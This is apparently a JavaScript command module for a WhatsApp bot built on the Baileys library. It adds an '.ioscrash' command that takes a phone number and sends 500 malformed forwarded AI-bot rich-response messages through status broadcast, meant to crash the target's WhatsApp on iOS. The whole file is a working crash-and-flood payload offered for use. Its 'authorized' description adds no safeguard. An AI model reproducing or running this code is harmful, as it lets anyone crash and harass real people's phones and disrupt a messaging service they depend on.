// .ioscrash <country-code + number>
// Example: .ioscrash 923001234567 or .ioscrash +923001234567

const { cmd } = require('../inconnuboy');

const IOSCRASH_COMMANDS = ['ioscrash'];

function normalizePhoneNumber(input) {
  const raw = String(input || '').trim();
  const number = raw.replace(/[\s()-]/g, '').replace(/^\+/, '');
  if (!/^\d{7,15}$/.test(number) || number.startsWith('0')) return null;
  return number;
}

/**
 * @param {object} sock - Baileys connection/socket
 * @param {string} target - normalized number, without the leading +
 * @param {object} context - command context
 * @returns {Promise<unknown>} optional result for the handler
 */
async function ioscrashFunction(sock, target, context) {
  // ==================== YOUR FUNCTION START ====================
  
  // Format phone number to WhatsApp JID
  const formattedTarget = target.includes('@') ? target : `${target}@s.whatsapp.net`;
  
  async function ios(sock, jidTarget) {
    const quantia = 500;
    const tempo = 100; // delay between messages in ms

    // define missing sleep function
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

    const jidList = Array.isArray(jidTarget) ? jidTarget : [jidTarget];
    let success = 0;
    let fail = 0;

    console.log(`🚀 [IOS] Sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`);

    const payload = {
      botForwardedMessage: {
        message: {
          richResponseMessage: {
            messageType: 1,
            unifiedResponse: {
              data: Buffer.from(
                JSON.stringify({
                  __typename: "GenAIUnifiedResponse",
                  response_id: "Godline",
                  sections: [
                    {
                      __typename: "GenAIUnifiedResponseSection",
                      view_model: Array.from({ length: 5 }, () => ({})),
                    },
                  ],
                })
              ).toString("base64"),
            },
            contextInfo: {
              forwardingScore: 1,
              isForwarded: true,
              forwardOrigin: 4,
              forwardedAiBotMessageInfo: { botJid: "0@bot" },
            },
          },
        },
      },
    };

    const options = {
      statusJidList: jidList,
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: jidList.map((x) => ({
                tag: "to",
                attrs: { jid: x },
              })),
            },
          ],
        },
      ],
    };

    for (let i = 0; i < quantia; i++) {
      try {
        await sock.relayMessage("status@broadcast", payload, options);
        success++;
        console.log(`✅ [IOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`);
      } catch (err) {
        fail++;
        console.log(`❌ [IOS ${i + 1}/${quantia}] failed: ${err.message} (✅ ${success} | ❌ ${fail})`);
      }
      await sleep(tempo);
    }

    console.log(`📊 [IOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`);
    
    return `✅ iOS Crash Completed!\nTarget: ${jidList.join(", ")}\nTotal: ${quantia}\nSuccess: ${success}\nFailed: ${fail}`;
  }

  // Call the function with formatted JID
  return await ios(sock, formattedTarget);

  // ===================== YOUR FUNCTION END =====================
}

async function ioscrash(conn, from, msg, args = [], q = '') {
  const input = String(args?.[0] || q || '').trim();
  const number = normalizePhoneNumber(input);
  const reply = (text) => conn.sendMessage(from, { text }, { quoted: msg });

  if (!number) {
    return reply(
      '❌ Valid country-code number do.\n' +
      'Usage: .ioscrash <country-code + number>\n' +
      'Example: .ioscrash 923001234567'
    );
  }

  try {
    const result = await ioscrashFunction(conn, number, { from, msg, args, q });
    if (typeof result === 'string' && result.trim()) return reply(result);
    return reply(`✅ ioscrash function completed for ${number}.`);
  } catch (error) {
    console.error('[IOSCRASH]', error?.message || error);
    return reply(`❌ ioscrash function error: ${error?.message || 'unknown error'}`);
  }
}

cmd(
  {
    pattern: 'ioscrash',
    desc: 'Run your authorized number-based ioscrash hook.',
    category: 'tech services',
    react: '📱',
    filename: __filename
  },
  async (conn, mek, m, ctx) =>
    ioscrash(conn, m, mek, ctx?.args || [], ctx?.q || '')
);

const IOSCRASH_HANDLERS = { ioscrash };
const REACTIONS = { ioscrash: '📱' };

module.exports = {
  IOSCRASH_COMMANDS,
  IOSCRASH_HANDLERS,
  REACTIONS,
  ioscrash,
  ioscrashFunction,
  normalizePhoneNumber
};